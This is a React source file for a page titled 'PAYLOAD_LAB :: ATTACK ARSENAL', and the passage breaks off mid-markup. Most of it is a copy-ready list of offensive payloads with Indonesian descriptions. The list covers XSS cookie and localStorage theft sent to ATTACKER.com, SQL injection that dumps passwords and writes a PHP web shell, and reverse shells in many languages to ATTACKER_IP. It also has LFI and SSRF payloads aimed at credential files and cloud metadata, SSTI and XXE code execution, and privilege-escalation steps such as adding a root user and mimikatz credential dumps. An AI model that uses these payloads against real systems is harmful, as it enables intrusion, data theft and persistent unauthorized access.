import { useState } from 'react';
import { GlitchText } from '@/components/HackerUI';
import { Copy, Check, ChevronDown, ChevronRight, Zap } from 'lucide-react';

interface Payload {
  label: string;
  payload: string;
  desc: string;
}

interface Category {
  id: string;
  name: string;
  color: string;
  icon: string;
  groups: { name: string; payloads: Payload[] }[];
}

const CATEGORIES: Category[] = [
  {
    id: 'xss',
    name: 'XSS',
    color: '#ff4500',
    icon: '⚡',
    groups: [
      {
        name: 'BASIC XSS',
        payloads: [
          { label: 'Basic Alert', payload: `<script>alert(1)</script>`, desc: 'Payload XSS paling dasar' },
          { label: 'Alert with domain', payload: `<script>alert(document.domain)</script>`, desc: 'Tampilkan domain target' },
          { label: 'Image onerror', payload: `<img src=x onerror=alert(1)>`, desc: 'XSS via broken image' },
          { label: 'SVG onload', payload: `<svg onload=alert(1)>`, desc: 'XSS via SVG element' },
          { label: 'Body onload', payload: `<body onload=alert(1)>`, desc: 'XSS via body event' },
          { label: 'Input autofocus', payload: `<input autofocus onfocus=alert(1)>`, desc: 'XSS via input focus event' },
          { label: 'Details open', payload: `<details open ontoggle=alert(1)>`, desc: 'XSS via HTML5 details element' },
          { label: 'Video onerror', payload: `<video src=1 onerror=alert(1)>`, desc: 'XSS via video error event' },
          { label: 'Audio onerror', payload: `<audio src=1 onerror=alert(1)>`, desc: 'XSS via audio error event' },
        ]
      },
      {
        name: 'FILTER BYPASS XSS',
        payloads: [
          { label: 'Case variation', payload: `<ScRiPt>alert(1)</ScRiPt>`, desc: 'Bypass filter case-sensitive' },
          { label: 'Double encode', payload: `%253Cscript%253Ealert(1)%253C%252Fscript%253E`, desc: 'Double URL encode untuk bypass WAF' },
          { label: 'Null byte', payload: `<scr\x00ipt>alert(1)</scr\x00ipt>`, desc: 'Null byte injection untuk bypass filter' },
          { label: 'HTML entities', payload: `<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>`, desc: 'XSS dengan HTML entities' },
          { label: 'JS protocol', payload: `javascript:alert(1)`, desc: 'Untuk bypass di href/src attribute' },
          { label: 'Data URI', payload: `<iframe src="data:text/html,<script>alert(1)</script>">`, desc: 'XSS via data URI scheme' },
          { label: 'Backtick attr', payload: "<img src=`x` onerror=alert(1)>", desc: 'Bypass quote filter dengan backtick' },
          { label: 'Polyglot', payload: `javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/"/+/onmouseover=1/+/[*/[]/+alert(1)//'>`, desc: 'Universal polyglot XSS' },
          { label: 'Without parentheses', payload: `<img src=x onerror=alert`+"`"+`1`+"`"+`>`, desc: 'XSS tanpa tanda kurung' },
          { label: 'Template literal', payload: `<script>alert\`1\`</script>`, desc: 'Gunakan template literal sebagai ganti ()' },
        ]
      },
      {
        name: 'STEAL COOKIE / SESSION',
        payloads: [
          { label: 'Cookie steal basic', payload: `<script>document.location='http://ATTACKER.com/steal?c='+document.cookie</script>`, desc: 'Kirim cookie korban ke server attacker' },
          { label: 'Fetch cookie', payload: `<script>fetch('http://ATTACKER.com/?c='+btoa(document.cookie))</script>`, desc: 'Kirim cookie via Fetch API (base64)' },
          { label: 'XHR cookie', payload: `<script>var x=new XMLHttpRequest();x.open('GET','http://ATTACKER.com/?c='+document.cookie);x.send()</script>`, desc: 'Kirim cookie via XMLHttpRequest' },
          { label: 'Image beacon', payload: `<img src="http://ATTACKER.com/?c="+document.cookie>`, desc: 'Cookie theft via image src (no JS)' },
          { label: 'localStorage steal', payload: `<script>fetch('http://ATTACKER.com/?ls='+btoa(JSON.stringify(localStorage)))</script>`, desc: 'Steal semua localStorage data' },
        ]
      },
      {
        name: 'DOM XSS',
        payloads: [
          { label: 'Hash-based', payload: `#<img src=x onerror=alert(1)>`, desc: 'DOM XSS via URL fragment/hash' },
          { label: 'innerHTML sink', payload: `<img src=x onerror=alert(1)>`, desc: 'Injeksi ke innerHTML sink' },
          { label: 'eval sink', payload: `alert(1)//`, desc: 'Injeksi ke eval() sink' },
          { label: 'document.write', payload: `<script>alert(1)</script>`, desc: 'Injeksi ke document.write sink' },
        ]
      }
    ]
  },
  {
    id: 'sqli',
    name: 'SQL INJECTION',
    color: '#00bfff',
    icon: '💉',
    groups: [
      {
        name: 'AUTHENTICATION BYPASS',
        payloads: [
          { label: 'OR 1=1', payload: `' OR 1=1--`, desc: 'Bypass login paling klasik' },
          { label: 'OR 1=1 (double quote)', payload: `" OR "1"="1`, desc: 'Versi double quote' },
          { label: 'OR 1=1 no comment', payload: `' OR '1'='1`, desc: 'Tanpa comment, cocok untuk form password' },
          { label: 'Admin bypass', payload: `admin'--`, desc: 'Login sebagai admin, abaikan password' },
          { label: 'OR true', payload: `' OR true--`, desc: 'Versi dengan boolean true' },
          { label: 'Hash bypass', payload: `' OR 1=1 LIMIT 1--`, desc: 'Dengan LIMIT untuk ambil satu record' },
          { label: 'Encoded bypass', payload: `%27+OR+1%3D1--`, desc: 'URL-encoded version untuk bypass WAF' },
        ]
      },
      {
        name: 'UNION-BASED',
        payloads: [
          { label: 'Find columns (NULL)', payload: `' ORDER BY 1--`, desc: 'Cari jumlah kolom dengan ORDER BY' },
          { label: 'Union select 2 cols', payload: `' UNION SELECT NULL,NULL--`, desc: 'Test dengan 2 kolom NULL' },
          { label: 'Union select 3 cols', payload: `' UNION SELECT NULL,NULL,NULL--`, desc: 'Test dengan 3 kolom NULL' },
          { label: 'Get DB version', payload: `' UNION SELECT NULL,@@version,NULL--`, desc: 'Ambil versi database (MySQL/MSSQL)' },
          { label: 'Get DB name', payload: `' UNION SELECT NULL,database(),NULL--`, desc: 'Ambil nama database aktif (MySQL)' },
          { label: 'List tables (MySQL)', payload: `' UNION SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=database()--`, desc: 'Tampilkan semua tabel dalam database' },
          { label: 'List columns', payload: `' UNION SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_name='users'--`, desc: 'Tampilkan kolom dari tabel users' },
          { label: 'Dump users', payload: `' UNION SELECT NULL,concat(username,':',password),NULL FROM users--`, desc: 'Dump username dan password' },
          { label: 'Read file (MySQL)', payload: `' UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL--`, desc: 'Baca file di server (butuh FILE privilege)' },
          { label: 'Write file', payload: `' UNION SELECT NULL,"<?php system($_GET['cmd']); ?>",NULL INTO OUTFILE '/var/www/html/shell.php'--`, desc: 'Tulis web shell ke server' },
        ]
      },
      {
        name: 'BLIND SQLi (TIME-BASED)',
        payloads: [
          { label: 'MySQL sleep', payload: `' AND SLEEP(5)--`, desc: 'Delay 5 detik jika vulnerable (MySQL)' },
          { label: 'MSSQL delay', payload: `'; WAITFOR DELAY '0:0:5'--`, desc: 'Delay 5 detik (Microsoft SQL Server)' },
          { label: 'PostgreSQL delay', payload: `'; SELECT pg_sleep(5)--`, desc: 'Delay 5 detik (PostgreSQL)' },
          { label: 'Oracle delay', payload: `' OR 1=1 AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)=0--`, desc: 'Delay (Oracle DB)' },
          { label: 'Conditional sleep', payload: `' AND IF(1=1,SLEEP(5),0)--`, desc: 'Sleep hanya jika kondisi benar (MySQL)' },
          { label: 'Boolean char check', payload: `' AND SUBSTRING(username,1,1)='a'--`, desc: 'Ekstrak karakter satu per satu (blind)' },
        ]
      },
      {
        name: 'ERROR-BASED',
        payloads: [
          { label: 'MySQL ExtractValue', payload: `' AND ExtractValue(1,CONCAT(0x7e,(SELECT version())))--`, desc: 'Error-based extraction (MySQL)' },
          { label: 'MySQL UpdateXML', payload: `' AND UpdateXML(1,CONCAT(0x7e,(SELECT database())),1)--`, desc: 'Error-based via UpdateXML' },
          { label: 'MSSQL convert error', payload: `' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--`, desc: 'Type conversion error untuk ekstrak data (MSSQL)' },
        ]
      },
    ]
  },
  {
    id: 'rce',
    name: 'RCE / CMD INJECT',
    color: '#ff0040',
    icon: '💣',
    groups: [
      {
        name: 'COMMAND INJECTION',
        payloads: [
          { label: 'Semicolon', payload: `; id`, desc: 'Eksekusi command id setelah command asli' },
          { label: 'And operator', payload: `&& id`, desc: 'Eksekusi jika command pertama sukses' },
          { label: 'Or operator', payload: `|| id`, desc: 'Eksekusi jika command pertama gagal' },
          { label: 'Pipe', payload: `| id`, desc: 'Pipe output ke command id' },
          { label: 'Backtick', payload: '`id`', desc: 'Subshell execution dengan backtick' },
          { label: 'Dollar subshell', payload: `$(id)`, desc: 'Subshell dengan $() syntax' },
          { label: 'Newline bypass', payload: `%0a id`, desc: 'Newline untuk bypass filter' },
          { label: 'Null byte bypass', payload: `%00; id`, desc: 'Null byte + semicolon bypass' },
          { label: 'Windows AND', payload: `& whoami`, desc: 'Command injection Windows' },
          { label: 'Windows pipe', payload: `| whoami`, desc: 'Pipe di Windows' },
        ]
      },
      {
        name: 'REVERSE SHELLS',
        payloads: [
          { label: 'Bash TCP', payload: `bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`, desc: 'Reverse shell via Bash TCP (paling umum)' },
          { label: 'Bash UDP', payload: `bash -i >& /dev/udp/ATTACKER_IP/4444 0>&1`, desc: 'Reverse shell via Bash UDP' },
          { label: 'Netcat mkfifo', payload: `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP 4444 >/tmp/f`, desc: 'Reverse shell Netcat dengan mkfifo' },
          { label: 'Python3', payload: `python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`, desc: 'Reverse shell Python3' },
          { label: 'Python2', payload: `python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("ATTACKER_IP",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'`, desc: 'Reverse shell Python2' },
          { label: 'PHP', payload: `php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'`, desc: 'Reverse shell PHP' },
          { label: 'Perl', payload: `perl -e 'use Socket;$i="ATTACKER_IP";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'`, desc: 'Reverse shell Perl' },
          { label: 'Ruby', payload: `ruby -rsocket -e'f=TCPSocket.open("ATTACKER_IP",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'`, desc: 'Reverse shell Ruby' },
          { label: 'PowerShell', payload: `powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("ATTACKER_IP",4444);$stream=$client.GetStream();[byte[]]$bytes=0..65535|%{0};while(($i=$stream.Read($bytes,0,$bytes.Length))-ne 0){;$data=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0,$i);$sendback=(iex $data 2>&1|Out-String);$sendback2=$sendback+"PS "+(pwd).Path+">";$sendbyte=([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()`, desc: 'Reverse shell PowerShell (Windows)' },
          { label: 'Golang', payload: `echo 'package main;import"os/exec";import"net";func main(){c,_:=net.Dial("tcp","ATTACKER_IP:4444");cmd:=exec.Command("/bin/sh");cmd.Stdin=c;cmd.Stdout=c;cmd.Stderr=c;cmd.Run()}' > /tmp/t.go && go run /tmp/t.go`, desc: 'Reverse shell Golang' },
          { label: 'AWK', payload: `awk 'BEGIN {s = "/inet/tcp/0/ATTACKER_IP/4444"; while(42) { do{ printf "shell>" |& s; s |& getline c; if(c){ while ((c |& getline) > 0) print $0 |& s; close(c); } } while(c != "exit") close(s); }}' /dev/null`, desc: 'Reverse shell AWK' },
        ]
      },
      {
        name: 'LISTENER (ATTACKER SIDE)',
        payloads: [
          { label: 'Netcat listener', payload: `nc -lvnp 4444`, desc: 'Buka listener Netcat di port 4444' },
          { label: 'Netcat any port', payload: `nc -lvnp PORT`, desc: 'Listener di port tertentu' },
          { label: 'Upgrade shell (Python)', payload: `python3 -c 'import pty;pty.spawn("/bin/bash")'`, desc: 'Upgrade ke fully interactive shell (step 1)' },
          { label: 'Upgrade shell (stty)', payload: `export TERM=xterm && stty rows 38 columns 116`, desc: 'Set terminal size setelah upgrade shell (step 2)' },
          { label: 'Rlwrap netcat', payload: `rlwrap nc -lvnp 4444`, desc: 'Listener dengan arrow key support' },
          { label: 'Socat listener', payload: `socat file:\`tty\`,raw,echo=0 tcp-listen:4444`, desc: 'Fully interactive shell dengan Socat' },
          { label: 'Socat payload', payload: `socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4444`, desc: 'Reverse shell Socat (untuk dijalankan di target)' },
        ]
      },
    ]
  },
  {
    id: 'lfi',
    name: 'LFI / PATH TRAVERSAL',
    color: '#ffd700',
    icon: '📁',
    groups: [
      {
        name: 'PATH TRAVERSAL',
        payloads: [
          { label: 'Basic traversal', payload: `../../../etc/passwd`, desc: 'Path traversal dasar ke /etc/passwd' },
          { label: 'URL encoded', payload: `..%2F..%2F..%2Fetc%2Fpasswd`, desc: 'URL-encoded path traversal' },
          { label: 'Double URL encoded', payload: `..%252F..%252F..%252Fetc%252Fpasswd`, desc: 'Double URL encode untuk bypass filter' },
          { label: 'Unicode bypass', payload: `..%c0%af..%c0%afetc%c0%afpasswd`, desc: 'Unicode/overlong encoding bypass' },
          { label: 'Null byte', payload: `../../../etc/passwd%00`, desc: 'Null byte untuk stop ekstensi file yang ditambahkan' },
          { label: 'Filter bypass dots', payload: `....//....//....//etc/passwd`, desc: 'Bypass filter yang hapus ../' },
        ]
      },
      {
        name: 'TARGET FILES LINUX',
        payloads: [
          { label: '/etc/passwd', payload: `/etc/passwd`, desc: 'Daftar user sistem Linux' },
          { label: '/etc/shadow', payload: `/etc/shadow`, desc: 'File hash password (butuh root)' },
          { label: '/etc/hosts', payload: `/etc/hosts`, desc: 'Konfigurasi hosts lokal' },
          { label: '/etc/crontab', payload: `/etc/crontab`, desc: 'Scheduled tasks sistem' },
          { label: '/proc/self/environ', payload: `/proc/self/environ`, desc: 'Environment variables proses web server' },
          { label: '/proc/self/cmdline', payload: `/proc/self/cmdline`, desc: 'Command line proses web server' },
          { label: 'Apache access log', payload: `/var/log/apache2/access.log`, desc: 'Log Apache — bisa untuk Log Poisoning' },
          { label: 'Nginx access log', payload: `/var/log/nginx/access.log`, desc: 'Log Nginx — bisa untuk Log Poisoning' },
          { label: '.bash_history', payload: `/home/USER/.bash_history`, desc: 'History command user — berisi info sensitif' },
          { label: 'SSH private key', payload: `/home/USER/.ssh/id_rsa`, desc: 'Private key SSH user' },
          { label: '/var/www/html/config.php', payload: `/var/www/html/config.php`, desc: 'File konfigurasi aplikasi web' },
          { label: 'PHP session', payload: `/var/lib/php/sessions/sess_SESSION_ID`, desc: 'File session PHP (untuk LFI to RCE)' },
        ]
      },
      {
        name: 'TARGET FILES WINDOWS',
        payloads: [
          { label: 'Win hosts', payload: `C:\\Windows\\System32\\drivers\\etc\\hosts`, desc: 'File hosts Windows' },
          { label: 'SAM database', payload: `C:\\Windows\\System32\\config\\SAM`, desc: 'SAM — database password Windows (butuh SYSTEM)' },
          { label: 'SYSTEM hive', payload: `C:\\Windows\\System32\\config\\SYSTEM`, desc: 'SYSTEM registry hive' },
          { label: 'Win ini', payload: `C:\\Windows\\win.ini`, desc: 'File konfigurasi Windows lama' },
          { label: 'IIS logs', payload: `C:\\inetpub\\logs\\LogFiles\\W3SVC1\\`, desc: 'Log IIS web server' },
          { label: 'Unattend.xml', payload: `C:\\Windows\\Panther\\Unattend.xml`, desc: 'File setup Windows — sering berisi password plaintext' },
        ]
      },
    ]
  },
  {
    id: 'ssrf',
    name: 'SSRF',
    color: '#a78bfa',
    icon: '🔄',
    groups: [
      {
        name: 'BASIC SSRF',
        payloads: [
          { label: 'Internal HTTP', payload: `http://127.0.0.1/`, desc: 'Akses localhost server' },
          { label: 'Internal HTTPS', payload: `https://127.0.0.1/`, desc: 'Akses localhost via HTTPS' },
          { label: 'localhost alias', payload: `http://localhost/`, desc: 'Gunakan alias localhost' },
          { label: 'IPv6 loopback', payload: `http://[::1]/`, desc: 'Loopback IPv6' },
          { label: 'Internal service', payload: `http://192.168.1.1/`, desc: 'Akses layanan internal network' },
          { label: 'AWS metadata', payload: `http://169.254.169.254/latest/meta-data/`, desc: 'AWS Instance Metadata Service (IMDS)' },
          { label: 'AWS user-data', payload: `http://169.254.169.254/latest/user-data`, desc: 'AWS user-data — sering berisi credentials' },
          { label: 'AWS IAM role', payload: `http://169.254.169.254/latest/meta-data/iam/security-credentials/`, desc: 'AWS IAM role credentials' },
          { label: 'GCP metadata', payload: `http://metadata.google.internal/computeMetadata/v1/`, desc: 'Google Cloud metadata endpoint' },
          { label: 'Azure metadata', payload: `http://169.254.169.254/metadata/instance?api-version=2021-02-01`, desc: 'Azure IMDS endpoint' },
        ]
      },
      {
        name: 'FILTER BYPASS',
        payloads: [
          { label: 'Decimal IP', payload: `http://2130706433/`, desc: '127.0.0.1 dalam format decimal' },
          { label: 'Octal IP', payload: `http://0177.0.0.1/`, desc: '127.0.0.1 dalam format octal' },
          { label: 'Hex IP', payload: `http://0x7f000001/`, desc: '127.0.0.1 dalam format hexadecimal' },
          { label: 'IPv6 mixed', payload: `http://0:0:0:0:0:ffff:127.0.0.1/`, desc: 'IPv4-mapped IPv6 address' },
          { label: 'URL scheme', payload: `file:///etc/passwd`, desc: 'Baca file lokal via file:// scheme' },
          { label: 'Dict protocol', payload: `dict://127.0.0.1:6379/info`, desc: 'SSRF ke Redis via dict:// (info dump)' },
          { label: 'Gopher to Redis', payload: `gopher://127.0.0.1:6379/_FLUSHALL%0d%0a`, desc: 'Gopher protocol untuk attack Redis' },
          { label: 'FTP SSRF', payload: `ftp://attacker.com/file`, desc: 'SSRF via FTP protocol' },
        ]
      },
    ]
  },
  {
    id: 'ssti',
    name: 'SSTI',
    color: '#00ff9d',
    icon: '🧩',
    groups: [
      {
        name: 'DETECTION PAYLOADS',
        payloads: [
          { label: 'Math test', payload: `{{7*7}}`, desc: 'Jika output 49 = vulnerable SSTI (Jinja2/Twig)' },
          { label: 'String multiply', payload: `{{'x'*7}}`, desc: 'Jika output "xxxxxxx" = Jinja2' },
          { label: 'ERB test', payload: `<%= 7*7 %>`, desc: 'Test Ruby ERB template (output 49)' },
          { label: 'Freemarker test', payload: `${7*7}`, desc: 'Test Freemarker/Velocity (Java)' },
          { label: 'Smarty test', payload: `{7*7}`, desc: 'Test Smarty (PHP)' },
          { label: 'Handlebars', payload: `{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require('child_process').exec('id');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}`, desc: 'Handlebars SSTI to RCE' },
        ]
      },
      {
        name: 'JINJA2 (PYTHON)',
        payloads: [
          { label: 'Read config', payload: `{{config}}`, desc: 'Tampilkan konfigurasi Flask/Django' },
          { label: 'Read secret key', payload: `{{config.SECRET_KEY}}`, desc: 'Baca secret key aplikasi Flask' },
          { label: 'OS command (Jinja2)', payload: `{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip()}}`, desc: 'RCE via Jinja2 SSTI (Python)' },
          { label: 'Simpler RCE', payload: `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}`, desc: 'RCE Jinja2 lebih sederhana' },
          { label: 'Filter bypass', payload: `{%if request['application']['__globals__']['__builtins__']['__import__']('os')['popen']('id')['read']()%}1{%endif%}`, desc: 'Jinja2 RCE dengan filter bypass' },
        ]
      },
      {
        name: 'TWIG (PHP)',
        payloads: [
          { label: 'PHP version', payload: `{{_self.env.registerUndefinedFilterCallback("phpversion")}}{{_self.env.getFilter("")}}`, desc: 'Cek versi PHP via Twig SSTI' },
          { label: 'RCE via Twig', payload: `{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`, desc: 'RCE via Twig template injection' },
          { label: 'System call', payload: `{{['id']|filter('system')}}`, desc: 'Eksekusi system command via Twig' },
        ]
      },
    ]
  },
  {
    id: 'xxe',
    name: 'XXE',
    color: '#ff6b35',
    icon: '📄',
    groups: [
      {
        name: 'BASIC XXE',
        payloads: [
          { label: 'Read /etc/passwd', payload: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`, desc: 'XXE klasik untuk baca /etc/passwd' },
          { label: 'Read Windows file', payload: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]><foo>&xxe;</foo>`, desc: 'XXE untuk baca file di Windows' },
          { label: 'SSRF via XXE', payload: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>`, desc: 'SSRF menggunakan XXE (AWS metadata)' },
          { label: 'OOB XXE', payload: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://ATTACKER.com/evil.dtd"> %xxe;]><foo>test</foo>`, desc: 'Out-of-band XXE untuk exfil data' },
          { label: 'Blind XXE (Error)', payload: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///nonexistent"> %xxe;]><foo>test</foo>`, desc: 'Blind XXE via error message' },
          { label: 'XXE in SVG', payload: `<?xml version="1.0"?><!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`, desc: 'XXE injection via SVG file upload' },
        ]
      },
    ]
  },
  {
    id: 'privesc',
    name: 'PRIVESC',
    color: '#ff9500',
    icon: '⬆️',
    groups: [
      {
        name: 'LINUX ENUMERATION',
        payloads: [
          { label: 'Current user info', payload: `id && whoami && hostname && uname -a`, desc: 'Info user dan sistem dasar' },
          { label: 'Sudo permissions', payload: `sudo -l`, desc: 'Cek apa yang boleh dijalankan sebagai sudo' },
          { label: 'SUID binaries', payload: `find / -perm -u=s -type f 2>/dev/null`, desc: 'Cari file dengan SUID bit — potensi privesc' },
          { label: 'SGID binaries', payload: `find / -perm -g=s -type f 2>/dev/null`, desc: 'Cari file dengan SGID bit' },
          { label: 'World writable', payload: `find / -perm -2 -type f 2>/dev/null`, desc: 'Cari file yang bisa ditulis siapa saja' },
          { label: 'Capabilities', payload: `/usr/sbin/getcap -r / 2>/dev/null`, desc: 'Cari binary dengan Linux capabilities' },
          { label: 'Crontabs', payload: `cat /etc/crontab && ls -la /etc/cron* && crontab -l`, desc: 'Cek scheduled tasks yang bisa dieksploitasi' },
          { label: 'Writable paths in PATH', payload: `echo $PATH && find / -writable -type d 2>/dev/null | grep -v proc`, desc: 'Cari direktori writable — PATH hijacking' },
          { label: 'Network info', payload: `netstat -tulpn 2>/dev/null || ss -tulpn`, desc: 'Port yang listening — layanan internal' },
          { label: 'Running processes', payload: `ps aux | grep -v '\[' | head -50`, desc: 'Proses yang sedang berjalan' },
          { label: 'Passwd writable?', payload: `ls -la /etc/passwd && ls -la /etc/shadow`, desc: 'Cek apakah /etc/passwd bisa ditulis' },
          { label: 'Find passwords', payload: `grep -r "password" /home /var/www /etc 2>/dev/null | grep -v Binary | head -30`, desc: 'Cari kata "password" di direktori umum' },
          { label: 'Check /etc/passwd hash', payload: `grep -v 'x' /etc/passwd`, desc: 'Cek user yang passwordnya ada di /etc/passwd' },
          { label: 'Interesting files', payload: `find / -name "*.conf" -o -name "*.config" -o -name "*.cfg" 2>/dev/null | grep -v proc | head -30`, desc: 'Cari file konfigurasi yang mungkin berisi credentials' },
          { label: 'History files', payload: `cat ~/.bash_history ~/.zsh_history ~/.python_history 2>/dev/null`, desc: 'Riwayat command — sering berisi password/token' },
        ]
      },
      {
        name: 'LINUX EXPLOIT TECHNIQUES',
        payloads: [
          { label: 'GTFObins sudo shell', payload: `sudo /usr/bin/find . -exec /bin/sh \; -quit`, desc: 'Dapatkan shell jika sudo find diizinkan (GTFObins)' },
          { label: 'Sudo vim shell', payload: `sudo vim -c ':!/bin/sh'`, desc: 'Shell via sudo vim' },
          { label: 'Sudo less shell', payload: `sudo less /etc/passwd` + ` → tekan !sh`, desc: 'Shell via sudo less (tekan ! lalu sh)' },
          { label: 'Sudo python shell', payload: `sudo python3 -c 'import os; os.system("/bin/bash")'`, desc: 'Shell via sudo python' },
          { label: 'Sudo awk shell', payload: `sudo awk 'BEGIN {system("/bin/bash")}'`, desc: 'Shell via sudo awk' },
          { label: 'Add root user', payload: `echo 'hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:root:/root:/bin/bash' >> /etc/passwd`, desc: 'Tambah user root jika /etc/passwd writable (hash: hacker)' },
          { label: 'SUID bash', payload: `cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p`, desc: 'Copy bash + set SUID untuk persistent access' },
          { label: 'PATH hijacking', payload: `echo '/bin/bash' > /tmp/ls && chmod +x /tmp/ls && export PATH=/tmp:$PATH`, desc: 'Buat binary palsu untuk PATH hijacking' },
        ]
      },
      {
        name: 'WINDOWS ENUMERATION',
        payloads: [
          { label: 'Whoami full', payload: `whoami /all`, desc: 'Info user Windows lengkap dengan privileges' },
          { label: 'System info', payload: `systeminfo | findstr /B /C:"OS" /C:"Hotfix"`, desc: 'Info OS dan patch yang terinstall' },
          { label: 'Network connections', payload: `netstat -ano | findstr LISTENING`, desc: 'Port yang sedang listening di Windows' },
          { label: 'Running services', payload: `wmic service list brief | findstr /i running`, desc: 'Layanan Windows yang sedang berjalan' },
          { label: 'Unquoted service paths', payload: `wmic service get name,displayname,pathname,startmode | findstr /i auto | findstr /i /v "C:\\Windows"`, desc: 'Cari unquoted service path — vulnerability umum' },
          { label: 'AlwaysInstallElevated', payload: `reg query HKCU\\SOFTWARE\\Policies\\Microsoft\\Windows\\Installer /v AlwaysInstallElevated`, desc: 'Cek AlwaysInstallElevated — bisa install MSI sebagai SYSTEM' },
          { label: 'Stored credentials', payload: `cmdkey /list`, desc: 'Lihat stored Windows credentials' },
          { label: 'SAM dump (mimikatz)', payload: `lsadump::sam`, desc: '[Mimikatz] Dump SAM database' },
          { label: 'Plaintext creds (mimikatz)', payload: `sekurlsa::logonpasswords`, desc: '[Mimikatz] Dump plaintext credentials dari memory' },
        ]
      },
    ]
  },
];

function CopyBtn({ text }: { text: string }) {
  const [copied, setCopied] = useState(false);
  return (
    <button
      onClick={() => { navigator.clipboard.writeText(text); setCopied(true); setTimeout(() => setCopied(false), 2000); }}
      className="p-1 text-primary/30 hover:text-primary transition-colors flex-shrink-0"
    >
      {copied ? <Check className="w-3.5 h-3.5 text-green-400" /> : <Copy className="w-3.5 h-3.5" />}
    </button>
  );
}

function GroupBlock({ group, color }: { group: { name: string; payloads: Payload[] }; color: string }) {
  const [open, setOpen] = useState(true);
  return (
    <div className="mb-3">
      <button
        onClick={() => setOpen(o => !o)}
        className="w-full flex items-center gap-2 text-left text-xs font-bold tracking-widest py-2 px-3 border border-primary/10 hover:border-primary/30 hover:bg-primary/5 transition-all"
        style={{ color }}
      >
        {open ? <ChevronDown className="w-3 h-3" /> : <ChevronRight className="w-3 h-3" />}
        {group.name}
        <span className="ml-auto text-primary/30 text-[10px]">[{group.payloads.length}]</span>
      </button>
      {open && (
        <div className="border border-t-0 border-primary/10 divide-y divide-primary/5">
          {group.payloads.map((p, i) => (
            <div key={i} className="group px-3 py-2 hover:bg-primary/5 transition-colors">
              <div className="flex items-start gap-2">
                <span className="text-primary/20 text-[10px] mt-1 w-4 flex-shrink-0">{String(i+1).padStart(2,'0')}</span>
                <div className="flex-1 min-w-0">
                  <div className="flex items-center gap-1 mb-1">
                    <span className="text-[10px] font-bold tracking-wider px-1 border border-current/30" style={{ color }}>{p.label}</span>
                  </div>
                  <div className="flex items-start gap-1">
                    <code className="text-[11px] text-primary/80 font-mono break-all leading-relaxed flex-1">{p.payload}</code>
                    <CopyBtn text={p.payload} />
                  </div>
                  <p className="text-[11px] text-primary/40 mt-0.5">{p.desc}</p>
                </div>
              </div>
            </div>
          ))}
        </div>
      )}
    </div>
  );
}

export default function PayloadLab() {
  const [activeCat, setActiveCat] = useState('xss');
  const [search, setSearch] = useState('');

  const cat = CATEGORIES.find(c => c.id === activeCat)!;
  const totalPayloads = CATEGORIES.reduce((a, c) => a + c.groups.reduce((b, g) => b + g.payloads.length, 0), 0);

  const filteredGroups = search.trim()
    ? cat.groups
        .map(g => ({ ...g, payloads: g.payloads.filter(p => p.label.toLowerCase().includes(search.toLowerCase()) || p.payload.toLowerCase().includes(search.toLowerCase()) || p.desc.toLowerCase().includes(search.toLowerCase())) }))
        .filter(g => g.payloads.length > 0)
    : cat.groups;

  return (
    <div className="space-y-5 pb-10">
      <header>
        <GlitchText text="// PAYLOAD_LAB :: ATTACK ARSENAL" className="text-3xl text-primary mb-1" />
        <p className="text-primary/60 text-sm">Koleksi payload siap pakai — {totalPayloads}+ attack vectors tersimpan.</p>
      </header>

      {/* Category tabs */}
      <div className="flex flex-wrap gap-1.5">
        {CATEGORIES.map(c => (
          <button
            key={c.id}
